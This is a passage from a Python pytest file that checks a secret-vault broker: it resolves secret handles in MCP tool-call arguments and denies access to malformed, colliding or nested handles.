                "endpoint": "https://api.github.com/graphql",
                "items[0].key": "mcpgov://secret/GH_TOKEN",
            },
        ),
        (
            "create_issue",
            {
                "url": "https://api.github.com/repos",
                "bad:key": "mcpgov://secret/GH_TOKEN",
            },
        ),
    ]
    for tool_name, bad_args in collision_cases:
        with pytest.raises(VaultAccessDenied) as exc_info:
            broker.resolve_call_arguments("github_srv", tool_name, bad_args, scrubber)
        assert str(exc_info.value) == OPAQUE_DENY_MESSAGE
    assert scrubber.registered_names == ()

    # Benign non-handle key containing '.' does not block valid nested handle resolution.
    out, handles = broker.resolve_call_arguments(
        "github_srv",
        "create_issue",
        {
            "meta.version": "1.0",
            "url": "https://api.github.com/repos",
            "headers": {"Authorization": "Bearer mcpgov://secret/GH_TOKEN"},
        },
        scrubber,
    )
    assert out["headers"]["Authorization"] == "Bearer ghp_9xK2mN7pQ4rT8vW1zA3bC5dE"
    assert handles == ["mcpgov://secret/GH_TOKEN"]


@pytest.mark.parametrize(
    "bad_args",
    [
        {"body": "mcpgov://secret/lowercase"},
        {"body": "mcpgov://secret/A"},
        {"body": "MCPGOV://SECRET/GH_TOKEN"},
        {"body": "McPgOv://SeCrEt/GH_TOKEN"},
        {"body": "mcpgov://secret/"},
        {"body": "mcpgov://secret/1LEADING"},
        {"body": "mcpgov://secret/GH_TOKENx"},
        {"body": "mcpgov://secret/" + "A" * 65},
        {"MCPGOV://SECRET/bad": "1"},
        {
            "url": "https://api.github.com/repos",
            "headers": {"Authorization": "mcpgov://secret/GH_TOKEN mcpgov://secret/lowercase"},
        },
    ],
)
def test_malformed_handles_fail_closed(tmp_path: Path, bad_args: dict[str, Any]) -> None:
    _, _, broker = _setup_broker_vault(tmp_path)
    scrubber = SecretScrubber()

    with pytest.raises(VaultAccessDenied) as exc_info:
        broker.resolve_call_arguments("github_srv", "create_issue", bad_args, scrubber)
    assert str(exc_info.value) == OPAQUE_DENY_MESSAGE
    assert scrubber.registered_names == ()


def test_post_substitution_remaining_handle_fails_closed(tmp_path: Path) -> None:
    vpath = tmp_path / ".mcpgov" / "vault.enc.json"
    info = init_vault(vpath, mode="env_key")
    env_key = info["env_key"]
    set_secret(
        vpath,
        "NESTED_HANDLE_TOK",
        "mcpgov://secret/INNER_TOK",
        allowed_calls=["srv:call_api:token"],
        env_key=env_key,
    )
    broker = VaultBroker(vpath, env_key=env_key)
    scrubber = SecretScrubber()

    with pytest.raises(VaultAccessDenied) as exc_info:
        broker.resolve_call_arguments(
            "srv",
            "call_api",
            {"token": "mcpgov://secret/NESTED_HANDLE_TOK"},
            scrubber,
        )
    assert str(exc_info.value) == OPAQUE_DENY_MESSAGE
    assert scrubber.registered_names == ()
